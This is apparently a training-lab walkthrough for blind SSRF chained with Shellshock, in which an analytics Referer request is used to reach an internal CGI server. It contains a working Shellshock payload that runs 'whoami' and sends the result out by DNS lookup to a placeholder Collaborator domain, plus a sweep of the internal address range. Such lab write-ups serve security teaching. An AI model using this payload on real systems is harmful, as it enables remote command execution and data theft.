# Blind SSRF with Shellshock exploitation

## 1. Lab Overview

The application sends the `Referer` value to analytics software. An internal server in the `192.168.0.0/24` range exposes a CGI endpoint affected by Shellshock. The objective is to locate the internal server and exfiltrate the operating-system username through a Collaborator DNS lookup.

## 2. Objective

Use the blind SSRF entry point to reach the internal CGI service, inject a Shellshock command through a forwarded header, and observe the username in a Collaborator interaction.

## 3. Walkthrough

### Confirm the analytics request

Send a product request to Repeater and observe that the analytics component causes a server-side request based on the `Referer` header.

![Initial product request](img/request.png)

A Collaborator interaction confirms that the header is processed by the internal analytics request.

![Initial Collaborator interaction](img/collaborator_hits.png)

### Control the forwarded user agent

Use a distinctive `User-Agent` value and check the Collaborator interaction again. The value is reflected in the internal request, making it a suitable location for a Shellshock function definition.

![Modified user agent value](img/modified_user_agent.png)

### Build the Shellshock payload

Use the following payload, replacing the Collaborator hostname with the one generated for the current Burp session:

```text
() { ignored;};/usr/bin/nslookup $(whoami).YOUR-COLLABORATOR-DOMAIN
```

Send the request through Intruder while varying the final octet from `1` through `254` in the internal address range.

![Intruder request for the internal range](img/intruder_request.png)

The Collaborator client shows DNS queries containing the result of `whoami`, identifying the vulnerable internal host and the operating-system username.

![Collaborator interaction containing the username](img/collaborator_showing_username.png)

![Lab success confirmation](img/success.png)

## 4. Supporting Files

This lab is carried out with Burp Repeater, Intruder, and Collaborator because the target address and out-of-band token are session-specific. No standalone implementation file is included.
